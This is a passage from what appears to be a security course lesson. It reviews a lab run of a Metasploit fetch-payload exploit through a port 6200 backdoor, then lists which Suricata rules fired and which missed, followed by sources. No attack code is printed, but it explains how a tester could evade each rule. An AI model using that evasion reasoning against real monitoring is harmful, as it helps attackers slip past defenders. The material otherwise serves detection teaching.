2. The real run printed seven conversations and the times 8.372927 and 15.098978. **The session's first data came about 8.4 seconds into the capture, most of that the wait between the automatic check and the exploit, and under four tenths of a second after the download began at 8.006. The third connection to port 6200, the backdoor's shell, stayed open for 7.2 seconds against the session's 7.0. The port 8080 row shows 6,578 bytes because the capture is cut; the response's `Content-Length` header says the real file was 1,188,612 bytes.**
3. The course ran this part as written on December 5, 2026, with the target restored first and its own capture: the session opened as before, the request named `Wget/1.10.2` as its client, and over that capture rules 1000711, 1000712 and 1000714 fired, 1000713 fired too, and 1000715 printed nothing. **Rule 1000715 depends on the tester's choice of download program and missed. Rules 1000711 and 1000712 depend on the download being a clear-text command line and plain HTTP, which the tester could also change with a different payload. Rule 1000714 depends only on the target having to call out, which every reverse payload must do.**

## Sources and further reading

Sources and facts checked as of December 5, 2026. The web pages below were read again on December 21, 2026, and every tool fact was read from the tool on the course's machines.

- Metasploit API documentation, [Rex::Post::Meterpreter::Packet](https://docs.metasploit.com/api/Rex/Post/Meterpreter/Packet.html): the packet header's fields and sizes, the per-packet key with no zero bytes, the XOR of everything after the key, and the encryption flag values.
- Metasploit Framework 6.4.135 on Kali 2026.1, read and run on December 5, 2026: the payload's options, the payload list (the `https` fetch payloads) and `help sessions`.
- Metasploit documentation, [How to use fetch payloads](https://docs.metasploit.com/docs/development/developing-modules/guides/how-to-use-fetch-payloads.html), and Rapid7, [Fetch Payloads: A Shorter Path from Command Injection to Metasploit Session](https://www.rapid7.com/blog/post/2023/05/25/fetch-payloads-a-shorter-path-from-command-injection-to-metasploit-session/) (May 25, 2023): what a fetch payload is and the download programs it can use.
- MITRE ATT&CK: [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/), [T1059.004 Unix Shell](https://attack.mitre.org/techniques/T1059/004/) and [T1003.008 /etc/passwd and /etc/shadow](https://attack.mitre.org/techniques/T1003/008/).
- Suricata 7.0.3 in WSL2 Ubuntu 24.04, read on December 5, 2026: `suricata --list-keywords` for `content`, `distance`, `file.data`, `byte_test`, `byte_extract`, `dsize`, `flow`, `tcp.flags`, `http.user_agent` and `startswith`.
- Emerging Threats Open rule set for Suricata 7.0.3, the course's copy downloaded on November 15, 2026 (53,432 rules): the one stock rule that fired.

---

Previous: [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)

[Module 22 overview](00_Module_overview.md)

Next: [Finding and removing Linux persistence](22-10_finding-and-removing-linux-persistence.md) (Lesson 22.10)
